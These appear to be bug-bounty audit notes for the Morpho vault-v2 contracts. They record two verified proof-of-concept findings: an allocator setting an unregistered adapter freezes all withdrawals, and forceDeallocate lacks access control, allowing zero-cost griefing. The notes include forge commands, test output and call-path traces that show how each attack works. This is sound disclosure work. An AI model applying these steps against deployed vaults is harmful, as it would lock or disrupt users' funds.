# PoC Notes — Morpho Protocol Audit

## Status: VERIFIED

All PoC tests compile and pass on vault-v2 commit `2f0c4a3885160371369362f624d2a6e9c94c399a`.

```
Ran 2 test suites in 24.78ms (18.53ms CPU time): 3 tests passed, 0 failed, 0 skipped (3 total tests)
```

---

## PoC 1: Allocator Freezes All Funds

**File:** `vault-v2/test/Finding1_PoC.t.sol`
**Test:** `test_allocator_blocks_withdrawals`

### What It Proves

1. Allocator calls `setLiquidityAdapterAndData(unregistered_address, "")` — no validation.
2. With vault idle = 0, `withdraw()` and `redeem()` revert with `NotAdapter()`.
3. `forceDeallocate()` with penalty > 0 also reverts when idle < penalty.
4. All withdrawal paths are blocked until owner fixes the adapter.

### Run

```bash
cd /workspaces/BUG-BOUNTY/vault-v2
forge test --match-contract Finding1_PoC -vvv
```

### Raw Output

```
Ran 1 test for test/Finding1_PoC.t.sol:Finding1_PoC
[PASS] test_allocator_blocks_withdrawals() (gas: 420167)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 10.37ms (2.99ms CPU time)
```

### Code Path

```
setLiquidityAdapterAndData(0xDEAD, "")           // L616 — no isAdapter check
withdraw(100e18, user, user)                      // L777
  → exit(100e18, shares, user, user)              // L793
    → idleAssets = 0 (all in adapter)
    → deallocateInternal(0xDEAD, data, 100e18)    // L596
      → require(isAdapter[0xDEAD])                // L600 → REVERT: NotAdapter
```

---

## PoC 2: forceDeallocate Bypasses Access Control

**File:** `vault-v2/test/Finding2_PoC.t.sol`
**Tests:** `test_anyone_can_forceDeallocate_zero_penalty`, `test_deallocate_requires_authorization`

### What It Proves

1. `deallocate()` correctly requires `isAllocator || isSentinel` — attacker blocked.
2. `forceDeallocate()` has NO such check — anyone can call.
3. With `forceDeallocatePenalty == 0` (default), zero-cost griefing: attacker deallocates victim's position without burning any shares.
4. Attacker can repeat indefinitely.

### Run

```bash
cd /workspaces/BUG-BOUNTY/vault-v2
forge test --match-contract Finding2_PoC -vvv
```

### Raw Output

```
Ran 2 tests for test/Finding2_PoC.t.sol:Finding2_PoC
[PASS] test_anyone_can_forceDeallocate_zero_penalty() (gas: 252084)
[PASS] test_deallocate_requires_authorization() (gas: 125028)
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 8.15ms (1.81ms CPU time)
```

### Code Path

```
deallocate(adapter, data, 100e18)                          // L591
  → require(isAllocator[attacker] || isSentinel[attacker]) // L592 → REVERT: Unauthorized

forceDeallocate(adapter, data, 100e18, victim)             // L822
  → deallocateInternal(adapter, data, 100e18)              // L826 — NO auth check
    → IAdapter(adapter).deallocate(...)                     // OK
    → SafeERC20Lib.safeTransferFrom(adapter, vault, 100e18) // OK
  → penaltyAssets = 100e18 * 0 / WAD = 0                   // L827
  → withdraw(0, vault, victim)                              // L828 — no-op
  → penaltyShares = 0                                       // Zero cost
```

### Note on Penalty > 0

With penalty > 0, `withdraw(penaltyAssets, address(this), onBehalf)` requires `allowance[onBehalf][msg.sender]`. Since `msg.sender` = attacker (not approved by victim), the withdraw underflows. This provides **partial mitigation** for the penalty case, but:

1. The zero-penalty case (default) is fully exploitable.
2. The authorization check is still missing from `forceDeallocate` itself.
3. If the attacker IS approved by the victim (e.g., via a separate DeFi interaction), the penalty case is also exploitable.

---

## Combined Run Output

```bash
cd /workspaces/BUG-BOUNTY/vault-v2
forge test --match-contract "Finding1_PoC|Finding2_PoC" -vvv
```

```
Compiling 1 files with Solc 0.8.28
Solc 0.8.28 finished in 4.99s
Compiler run successful!

Ran 1 test for test/Finding1_PoC.t.sol:Finding1_PoC
[PASS] test_allocator_blocks_withdrawals() (gas: 420167)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 10.37ms (2.99ms CPU time)

Ran 2 tests for test/Finding2_PoC.t.sol:Finding2_PoC
[PASS] test_anyone_can_forceDeallocate_zero_penalty() (gas: 252084)
[PASS] test_deallocate_requires_authorization() (gas: 125028)
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 8.15ms (1.81ms CPU time)

Ran 2 test suites in 24.78ms (18.53ms CPU time): 3 tests passed, 0 failed, 0 skipped (3 total tests)
```

---

## Environment

- Foundry: forge 1.7.1
- Solc: 0.8.28
- vault-v2 commit: `2f0c4a3885160371369362f624d2a6e9c94c399a`
- Submodules: fixed via `git config url."https://github.com/".insteadOf "git@github.com:"`
